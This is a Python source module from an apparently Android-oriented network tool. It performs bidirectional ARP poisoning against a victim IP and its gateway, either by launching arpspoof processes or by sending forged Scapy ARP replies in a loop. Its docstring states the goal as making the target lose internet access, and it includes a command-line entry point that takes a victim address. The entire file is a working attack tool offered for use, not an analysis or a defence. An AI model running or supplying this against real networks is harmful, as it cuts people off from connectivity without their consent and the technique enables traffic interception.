"""
ARP Poison Module — bidirectional ARP spoofing via arpspoof (preferred)
with fallback to Scapy when dsniff is not available.

Why arpspoof first?
    Scapy requires raw socket access at the kernel level. Android
    blocks this even with root. arpspoof uses a native implementation
    compatible with the Android kernel.

Attack flow (arpspoof mode):
    proc1: arpspoof -i <iface> -t <VICTIM>  <GATEWAY>
        → tells the VICTIM that the GATEWAY is at our MAC
    proc2: arpspoof -i <iface> -t <GATEWAY> <VICTIM>
        → tells the GATEWAY that the VICTIM is at our MAC
    Result: traffic goes nowhere → target loses internet.

On Ctrl+C both processes are terminated; arpspoof sends legitimate
ARP replies during shutdown, restoring the table on both sides.

NOTE: The dsniff package (which provides arpspoof) is NOT available
in Termux. On Linux: apt install dsniff. Otherwise, install scapy
(`pip install scapy`) and the native Python fallback will be used.
"""

import ipaddress
import re
import subprocess
import sys
import time
from threading import Event

from rich import print as rprint

from droidnet.core.logger import get_logger
from droidnet.core.markup import esc
from droidnet.platform.utils import check_root, get_default_iface, resolve_command

log = get_logger(__name__)

_IFACE_RE = re.compile(r"^[A-Za-z0-9][A-Za-z0-9._-]{0,14}$")


def _valid_iface(iface: str) -> bool:
    """True when *iface* is a safe Linux network interface name (no path/flag chars)."""
    return isinstance(iface, str) and bool(_IFACE_RE.fullmatch(iface))


def _valid_ip(addr: str) -> bool:
    """True when *addr* is a valid IPv4 address."""
    try:
        ipaddress.IPv4Address(addr)
        return True
    except ValueError:
        return False

# Scapy is optional — only used if arpspoof is missing.
try:
    from scapy.all import ARP, Ether, sendp, srp, get_if_hwaddr
    _SCAPY_OK = True
except (ImportError, OSError):
    _SCAPY_OK = False


def _arpspoof_available() -> bool:
    """Return True if arpspoof is found in PATH or standard sbin directories."""
    return resolve_command("arpspoof") is not None


# ══════════════════════════════════════════════════════════════════
#  Fallback Scapy (when dsniff is missing)
# ══════════════════════════════════════════════════════════════════

def _resolve_mac(ip: str, iface: str, timeout: float = 3.0) -> str | None:
    """Returns the MAC of *ip* via ARP request, or None if it doesn't respond."""
    try:
        ans, _ = srp(
            Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip),
            iface=iface, timeout=timeout, verbose=False,
        )
    except Exception as exc:
        log.warning("ARP resolve failed ip=%s iface=%s: %s", ip, iface, exc)
        rprint(f"[red]ARP resolve failed for {esc(ip)}: {esc(exc)}[/red]")
        return None
    for _, rcv in ans:
        return rcv.hwsrc
    return None


def _poison_scapy(
    target_ip: str,
    gateway_ip: str,
    iface: str,
    interval: float = 2.0,
    stop_event: Event | None = None,
) -> None:
    """
    ARP poisoning loop using Scapy.

    Resolves real MACs of victim and gateway, sends forged replies at
    intervals of *interval* seconds, and upon exit sends a burst of
    replies with original MACs to repair both ARP tables.
    """
    stop_event = stop_event or Event()
    rprint("[dim][·] Resolving victim and gateway MACs...[/dim]")
    target_mac  = _resolve_mac(target_ip,  iface)
    gateway_mac = _resolve_mac(gateway_ip, iface)
    if not target_mac or not gateway_mac:
        log.warning("ARP poison aborted: could not resolve MACs target=%s gateway=%s iface=%s",
                    target_ip, gateway_ip, iface)
        rprint("[bold red][✗] Could not resolve MACs (hosts down or incorrect iface?).[/bold red]")
        return

    try:
        our_mac = get_if_hwaddr(iface)
    except Exception as exc:
        log.warning("ARP poison aborted: could not read MAC iface=%s: %s", iface, exc)
        rprint(f"[bold red][✗] Could not read MAC from {esc(iface)}: {esc(exc)}[/bold red]")
        return

    rprint(f"  Victim MAC : [cyan]{esc(target_mac)}[/cyan]")
    rprint(f"  Gateway MAC : [cyan]{esc(gateway_mac)}[/cyan]")
    rprint(f"  Our MAC    : [cyan]{esc(our_mac)}[/cyan]")
    rprint("  [dim]Ctrl+C to stop and restore.[/dim]\n")

    poison_target  = Ether(dst=target_mac)  / ARP(op=2, psrc=gateway_ip,
                                                  hwsrc=our_mac,
                                                  pdst=target_ip,
                                                  hwdst=target_mac)
    poison_gateway = Ether(dst=gateway_mac) / ARP(op=2, psrc=target_ip,
                                                  hwsrc=our_mac,
                                                  pdst=gateway_ip,
                                                  hwdst=gateway_mac)
    restore_target  = Ether(dst=target_mac)  / ARP(op=2, psrc=gateway_ip,
                                                   hwsrc=gateway_mac,
                                                   pdst=target_ip,
                                                   hwdst=target_mac)
    restore_gateway = Ether(dst=gateway_mac) / ARP(op=2, psrc=target_ip,
                                                   hwsrc=target_mac,
                                                   pdst=gateway_ip,
                                                   hwdst=gateway_mac)

    sent = 0
    log.info("ARP poison started backend=scapy target=%s gateway=%s iface=%s",
             target_ip, gateway_ip, iface)
    try:
        while not stop_event.is_set():
            sendp(poison_target,  iface=iface, verbose=False)
            sendp(poison_gateway, iface=iface, verbose=False)
            sent += 2
            rprint(f"  [dim][→] Poisoned packets: {sent}[/dim]", end="\r")
            stop_event.wait(interval)
    except KeyboardInterrupt:
        rprint("\n[bold yellow][!][/bold yellow] Restoring ARP (5 bursts)...")
    finally:
        for _ in range(5):
            for frame in (restore_target, restore_gateway):
                try:
                    sendp(frame, iface=iface, verbose=False)
                except Exception as exc:
                    log.warning("ARP restoration failed iface=%s: %s", iface, exc)
                    rprint(f"[yellow]ARP restoration failed: {esc(exc)}[/yellow]")
            time.sleep(0.2)
        log.info("ARP poison stopped backend=scapy target=%s gateway=%s iface=%s packets=%d",
                 target_ip, gateway_ip, iface, sent)
        rprint("[dim]ARP response stopped; restoration attempted.[/dim]")


def poison(target_ip: str, gateway_ip: str, iface: str = "wlan0",
           stop_event: Event | None = None) -> None:
    """
    Run a bidirectional ARP poisoning attack against *target_ip*.

    Blocks until Ctrl+C, then restores the ARP table on both ends.

    Backend:
        1. arpspoof (preferred, requires dsniff).
        2. Scapy fallback if dsniff is missing but scapy is present.

    Args:
        target_ip  : IP of the device to cut off.
        gateway_ip : IP of the network gateway/router.
        iface      : Network interface to use (default: wlan0).
    """
    stop_event = stop_event or Event()
    if stop_event.is_set():
        return
    if not _valid_ip(target_ip):
        log.warning("ARP poison rejected: invalid victim IP %r", target_ip)
        rprint(f"[bold red][✗] Invalid victim IP: {esc(target_ip)}[/bold red]")
        return
    if not _valid_ip(gateway_ip):
        log.warning("ARP poison rejected: invalid gateway IP %r", gateway_ip)
        rprint(f"[bold red][✗] Invalid gateway IP: {esc(gateway_ip)}[/bold red]")
        return
    if not _valid_iface(iface):
        log.warning("ARP poison rejected: invalid interface %r", iface)
        rprint(f"[bold red][✗] Invalid network interface: {esc(iface)}[/bold red]")
        return
    if not _arpspoof_available():
        if _SCAPY_OK:
            rprint("[yellow][!][/yellow] arpspoof not found; using Scapy fallback.")
            rprint("[bold red][☠][/bold red] Poisoning ARP (Scapy)...")
            rprint(f"  Victim : [cyan]{esc(target_ip)}[/cyan]")
            rprint(f"  Gateway : [cyan]{esc(gateway_ip)}[/cyan]")
            rprint(f"  Iface   : [cyan]{esc(iface)}[/cyan]")
            _poison_scapy(target_ip, gateway_ip, iface, stop_event=stop_event)
            return
        log.warning("ARP poison aborted: neither arpspoof nor scapy available")
        rprint("[bold red][✗] arpspoof not found and Scapy unavailable. Check installation and socket permissions.[/bold red]")
        rprint("[dim]On Linux: sudo apt install dsniff  (or pip install scapy)[/dim]")
        rprint("[dim]On Termux: pip install scapy (Android usually blocks raw sockets)[/dim]")
        return

    rprint("[bold red][☠][/bold red] Poisoning ARP...")
    rprint(f"  Victim : [cyan]{esc(target_ip)}[/cyan]")
    rprint(f"  Gateway : [cyan]{esc(gateway_ip)}[/cyan]")
    rprint(f"  Iface   : [cyan]{esc(iface)}[/cyan]")
    rprint("  [dim]Ctrl+C to stop and restore.[/dim]\n")

    arpspoof = resolve_command("arpspoof") or "arpspoof"
    processes = []
    try:
        for target, source in ((target_ip, gateway_ip), (gateway_ip, target_ip)):
            if stop_event.is_set():
                return
            processes.append(subprocess.Popen(
                [arpspoof, "-i", iface, "-t", target, source],
                stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
            ))
        log.info("ARP poison started backend=arpspoof target=%s gateway=%s iface=%s",
                 target_ip, gateway_ip, iface)
        # Brief grace period so an immediate arpspoof startup failure (bad iface,
        # unresolvable MAC, missing permissions) is caught by poll() BEFORE
        # stop_event.wait() marks the cut active in the guard journal.
        time.sleep(0.15)
        # Blocks until either arpspoof dies (or Ctrl+C).
        # If one falls, the attack is incomplete and we must stop the other.
        while all(p.poll() is None for p in processes) and not stop_event.wait(0.5):
            pass
        if any(p.poll() is not None for p in processes):
            log.warning("arpspoof terminated unexpectedly target=%s gateway=%s iface=%s",
                        target_ip, gateway_ip, iface)
            rprint("[bold yellow][!][/bold yellow] An arpspoof process terminated. Cleaning up...")
    except KeyboardInterrupt:
        rprint("\n[bold yellow][!][/bold yellow] Stopping and restoring network...")
    finally:
        # Signal all live processes first so neither keeps poisoning while we wait on the other.
        to_wait = []
        for p in processes:
            if p.poll() is None:
                p.terminate()
                to_wait.append(p)
        for p in to_wait:
            try:
                p.wait(timeout=5)
            except subprocess.TimeoutExpired:
                p.kill()
                p.wait()
        if processes:
            log.info("ARP poison stopped backend=arpspoof target=%s gateway=%s iface=%s",
                     target_ip, gateway_ip, iface)
        rprint("[dim]ARP response processes stopped.[/dim]")


if __name__ == "__main__":
    if not check_root():
        rprint("[red][✗] Root required.[/red]")
        sys.exit(1)

    if len(sys.argv) < 3:
        rprint("[yellow]Usage: python -m droidnet.modules.spoofer <VICTIM_IP> <GATEWAY_IP> [IFACE][/yellow]")
        sys.exit(1)

    _target  = sys.argv[1]
    _gateway = sys.argv[2]
    _iface   = sys.argv[3] if len(sys.argv) > 3 else get_default_iface()
    poison(_target, _gateway, _iface)
